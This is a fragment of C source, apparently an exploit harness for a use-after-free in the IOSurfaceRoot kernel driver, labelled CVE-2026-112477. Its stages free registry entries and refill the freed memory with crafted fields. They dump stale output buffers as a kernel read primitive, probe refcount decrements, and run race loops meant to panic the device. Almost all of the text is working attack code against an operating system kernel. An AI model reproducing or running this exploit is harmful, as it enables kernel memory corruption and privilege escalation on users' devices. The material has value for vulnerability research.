    IOServiceClose(c);
}

// ---- Stage E6: (1) dump of the dup out buffer on a stale hit (kernel READ primitive);
// (2) id-sweep: groom id = real surface id+N — an echo to another handle = parsing;
// (3) fake-id shift across the qword slots f0..f2 (the entry layout may start differently).
static void stageE6(int shape) {
    LOGF("[uaf][E6] === stage E6: dup out-dump + id-sweep + slot-shift ===");
    io_connect_t c = 0;
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { LOGF("[uaf][E6] open fail"); return; }
    uint64_t in[3] = {1,2,3};

    // --- (1) dump of the dup structureOutput on the stale entry after the groom ---
    {
        mach_port_t wp = newWakePort();
        callSel(c, SEL_REG, in, 24, shape, wp);
        callSel(c, SEL_DEREG, in, 24, 0, wp);
        uint64_t f[6] = {0x21, 0xAABBCCDDEEFF0011ull, 0x1234567890ABCDEFull, 0x5555555555555555ull, 0x4141414141414141ull, 0x43414E415259ull};
        groomRawFields(f, 6, 24);
        uint8_t out[256]; uint32_t olen = sizeof(out);
        memset(out, 0xCC, sizeof(out));
        // dup with structureOutput: duplicate callSel manually with an out buffer
        uint64_t ref = 0x1122334455667788ull; uint32_t soc = 0;
        kern_return_t r = IOConnectCallAsyncMethod(c, SEL_REG, wp, &ref, 1, NULL,0, in,24, out,&olen, NULL,NULL);
        LOGF("[uaf][E6] dup-out rc=0x%x olen=%u", (uint32_t)r, olen);
        if (r == 0 && olen) {
            for (uint32_t o = 0; o + 8 <= olen && o < 64; o += 8)
                LOGF("[uaf][E6] out[%u]=0x%016llx", o, *(uint64_t *)(out + o));
        }
        // comparison with the baseline: dup on a LIVE entry (without groom)
        uint8_t out2[256]; uint32_t olen2 = sizeof(out2); memset(out2, 0xCC, sizeof(out2));
        kern_return_t r2 = IOConnectCallAsyncMethod(c, SEL_REG, wp, &ref, 1, NULL,0, in,24, out2,&olen2, NULL,NULL);
        LOGF("[uaf][E6] dup-out baseline rc=0x%x olen=%u", (uint32_t)r2, olen2);
        if (r2 == 0 && olen2) {
            for (uint32_t o = 0; o + 8 <= olen2 && o < 64; o += 8)
                LOGF("[uaf][E6] base-out[%u]=0x%016llx", o, *(uint64_t *)(out2 + o));
        }
        freeGroom(); dropPort(wp);
    }

    // --- (2) id-sweep: groom id = real surface id+1..+4 ---
    {
        IOSurfaceRef_ s = mkSurface();
        uint32_t sid = s && pGetID ? pGetID(s) : 0;
        LOGF("[uaf][E6] real surface id=0x%x", sid);
        if (sid) {
            for (int d = 1; d <= 4; d++) {
                mach_port_t wp = newWakePort();
                callSel(c, SEL_REG, in, 24, shape, wp);
                callSel(c, SEL_DEREG, in, 24, 0, wp);
                uint64_t f[6] = {0x21, (uint64_t)(sid + d), 0, 0, 0x4141414141414141ull, 0x43414E415259ull};
                groomRawFields(f, 6, 24);
                kern_return_t rdup = callSel(c, SEL_REG, in, 24, shape, wp);
                LOGF("[uaf][E6] id-sweep id+%-2d dup=0x%x", d, (uint32_t)rdup);
                freeGroom(); dropPort(wp); usleep(2000);
            }
            if (s) CFRelease(s);
        }
    }

    // --- (3) fake-id shift across the qword slots f0..f2 ---
    for (int slot = 0; slot < 3; slot++) {
        int hits = 0; uint32_t lastDup = 0;
        for (int i = 0; i < 5; i++) {
            mach_port_t wp = newWakePort();
            callSel(c, SEL_REG, in, 24, shape, wp);
            callSel(c, SEL_DEREG, in, 24, 0, wp);
            uint64_t f[6] = {0x4141414141414141ull, 0x4141414141414141ull, 0x4141414141414141ull, 0, 0, 0x43414E415259ull};
            f[slot] = 0x21;
            groomRawFields(f, 6, 24);
            kern_return_t rdup = callSel(c, SEL_REG, in, 24, shape, wp);
            if (rdup != 0xE00002C9) hits++;
            lastDup = (uint32_t)rdup;
            freeGroom(); dropPort(wp); usleep(2000);
        }
        LOGF("[uaf][E6] slot%d=0x21 hits=%d/5 dup=0x%x", slot, hits, lastDup);
    }
    IOServiceClose(c);
}

// ---- Stage E7: sync dup-out dump + size sweep + refcnt-decrement + zero-ctrl ----

static void stageE7(int shape) {
    LOGF("[uaf][E7] === stage E7: sync dup-out + size-sweep + refcnt-dec + zero-ctrl ===");
    io_connect_t c = 0;
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { LOGF("[uaf][E7] open fail"); return; }
    uint64_t in[3] = {1,2,3};

    // --- (1) SYNC dup with structureOutput: stale-hit dump vs baseline ---
    {
        uint8_t out[256]; uint32_t olen = sizeof(out); memset(out, 0xCC, sizeof(out));
        mach_port_t wp = newWakePort();
        callSel(c, SEL_REG, in, 24, shape, wp);
        callSel(c, SEL_DEREG, in, 24, 0, wp);
        uint64_t f[6] = {0x21, 0xAABBCCDDEEFF0011ull, 0x1234567890ABCDEFull, 0x5555555555555555ull, 0x4141414141414141ull, 0x43414E415259ull};
        groomRawFields(f, 6, 24);
        kern_return_t r = IOConnectCallMethod(c, SEL_REG, NULL, 0, in, 24, NULL, NULL, out, &olen);
        LOGF("[uaf][E7] sync dup-out rc=0x%x olen=%u", (uint32_t)r, olen);
        if (r == 0 && olen)
            for (uint32_t o = 0; o + 8 <= olen && o < 64; o += 8)
                LOGF("[uaf][E7] out[%u]=0x%016llx", o, *(uint64_t *)(out + o));
        freeGroom();
        uint8_t out2[256]; uint32_t olen2 = sizeof(out2); memset(out2, 0xCC, sizeof(out2));
        callSel(c, SEL_REG, in, 24, shape, wp);   // fresh live entry
        kern_return_t r2 = IOConnectCallMethod(c, SEL_REG, NULL, 0, in, 24, NULL, NULL, out2, &olen2);
        LOGF("[uaf][E7] base sync dup-out rc=0x%x olen=%u", (uint32_t)r2, olen2);
        if (r2 == 0 && olen2)
            for (uint32_t o = 0; o + 8 <= olen2 && o < 64; o += 8)
                LOGF("[uaf][E7] base-out[%u]=0x%016llx", o, *(uint64_t *)(out2 + o));
        dropPort(wp);
    }

    // --- (2) size sweep 32/48/64: id marker in EVERY qword ---
    {
        IOSurfaceRef_ s = mkSurface();
        uint32_t sid = s && pGetID ? pGetID(s) : 0;
        int sizes[] = {32, 48, 64};
        for (int si = 0; si < 3; si++) {
            int sz = sizes[si]; int nq = sz / 8;
            uint64_t f[16]; for (int q = 0; q < nq; q++) f[q] = sid ? (uint64_t)(sid + 1) : 0x21;
            mach_port_t wp = newWakePort();
            callSel(c, SEL_REG, in, 24, shape, wp);
            callSel(c, SEL_DEREG, in, 24, 0, wp);
            groomRawFields(f, nq, sz);
            kern_return_t rdup = callSel(c, SEL_REG, in, 24, shape, wp);
            LOGF("[uaf][E7] sz=%d all-id dup=0x%x (%s)", sz, (uint32_t)rdup, rcName((uint32_t)rdup));
            freeGroom(); dropPort(wp); usleep(2000);
        }
        if (s) CFRelease(s);
    }

    // --- (3) refcnt-decrement probe: f0={N}, a series of dereg — how many dereg until the code changes ---
    {
        for (int trial = 0; trial < 4; trial++) {
            static const uint64_t f0v[4] = {1, 2, 3, 0x21};
            uint64_t f[6] = {f0v[trial], 0xAABBCCDDEEFF0011ull, 0, 0, 0x4141414141414141ull, 0x43414E415259ull};
            mach_port_t wp = newWakePort();
            callSel(c, SEL_REG, in, 24, shape, wp);
            callSel(c, SEL_DEREG, in, 24, 0, wp);
            groomRawFields(f, 6, 24);
            LOGF("[uaf][E7] refcnt-dec f0=%llu seq:", (unsigned long long)f0v[trial]);
            for (int k = 0; k < 6; k++) {
                kern_return_t rd = callSel(c, SEL_DEREG, in, 24, 0, wp);
                LOGF("[uaf][E7]   dereg#%d -> 0x%x (%s)", k + 1, (uint32_t)rd, rcName((uint32_t)rd));
                if (rd != 0 && rd != 0xE00002C9) break;
            }
            kern_return_t rdup = callSel(c, SEL_REG, in, 24, shape, wp);
            LOGF("[uaf][E7]   final dup=0x%x", (uint32_t)rdup);
            freeGroom(); dropPort(wp); usleep(2000);
        }
    }

    // --- (4) control: zero buffer vs content — is dup=0x0 the same? ---
    {
        for (int variant = 0; variant < 2; variant++) {
            int hits = 0; uint32_t lastDup = 0;
            for (int i = 0; i < 5; i++) {
                mach_port_t wp = newWakePort();
                callSel(c, SEL_REG, in, 24, shape, wp);
                callSel(c, SEL_DEREG, in, 24, 0, wp);
                if (variant == 0) {
                    uint64_t z[6] = {0,0,0,0,0,0};
                    groomRawFields(z, 6, 24);
                } else {
                    uint64_t f[6] = {0x21, 0xAABBCCDDEEFF0011ull, 0x1234567890ABCDEFull, 0x5555555555555555ull, 0x4141414141414141ull, 0x43414E415259ull};
                    groomRawFields(f, 6, 24);
                }
                kern_return_t rdup = callSel(c, SEL_REG, in, 24, shape, wp);
                if (rdup == 0) hits++;
                lastDup = (uint32_t)rdup;
                freeGroom(); dropPort(wp); usleep(2000);
            }
            LOGF("[uaf][E7] ctrl variant=%s hits=%d/5 lastDup=0x%x", variant ? "content" : "zero", hits, lastDup);
        }
    }
    IOServiceClose(c);
}

int nj_entry_isurf_uaf(void) {
    LOGF("[uaf] === CVE-2026-112477 IOSurfaceRoot registry UAF (mode 407) ===");
    loadIOSurface();
    if (findService() != 0) return -1;

    int shape = calibrate();
    if (shape < 0) { LOGF("[uaf] calib FAIL — sel17 async unavailable"); return -2; }

    int okB = stageB(shape);
    if (okB < 120) LOGF("[uaf][B] WARNING: not all 120 — possibly 27.2 (0xE00002D8 = sticky +0xf1)");

    // Stage E3: false-positive controls before escalation
    stageE3(shape);

    if (okB >= 100) {
        stageE(shape);   // old oracle (baseline information)
        stageE2(shape);  // v2: dup/dereg stale-read oracle + sweep of input sizes
        stageE4(shape);  // v3: field mapping f[0] + dereg-effect (decrement probe)
        stageE5(shape);  // v4: content-dependence — does the kernel read the groom buffer fields?
        stageE6(shape);  // v5: dup out-dump + id-sweep + slot-shift
        stageE7(shape);  // v6: sync dup-out + size-sweep + refcnt-dec + zero-ctrl
    } else {
        LOGF("[uaf][E] SKIP: registry stub unstable (%d/120) — the write stage is dangerous, walk only", okB);
    }

    // Stage D: background render loop (walk provocation of the GPU workloop)
    gRenderRun = 1;
    pthread_t rth; pthread_create(&rth, NULL, renderLoop, NULL);

    // Stage C: seed hunt, order by runbook priority
    LOGF("[uaf][C] phase 1: V_RACE8 x40");
    for (int i = 0; i < 40; i++) v_race8(shape, i);
    LOGF("[uaf][C] phase 2: V_BIG x30");
    for (int i = 0; i < 30; i++) v_big(shape, i);
    LOGF("[uaf][C] phase 3: V_SURFCH x40");
    for (int i = 0; i < 40; i++) v_surfch(shape, i);
    LOGF("[uaf][C] phase 4: V_DEREG18 x40");
    for (int i = 0; i < 40; i++) v_dereg18(shape, i);

    gRenderRun = 0; pthread_join(rth, NULL);
    LOGF("[uaf] DONE — survived. A panic = the 'begin without end' fingerprint; check the panic log.");
    LOGF("[uaf] If 0 panics: freshly booted device with <15 min uptime (the author's condition).");
    return 0;
}
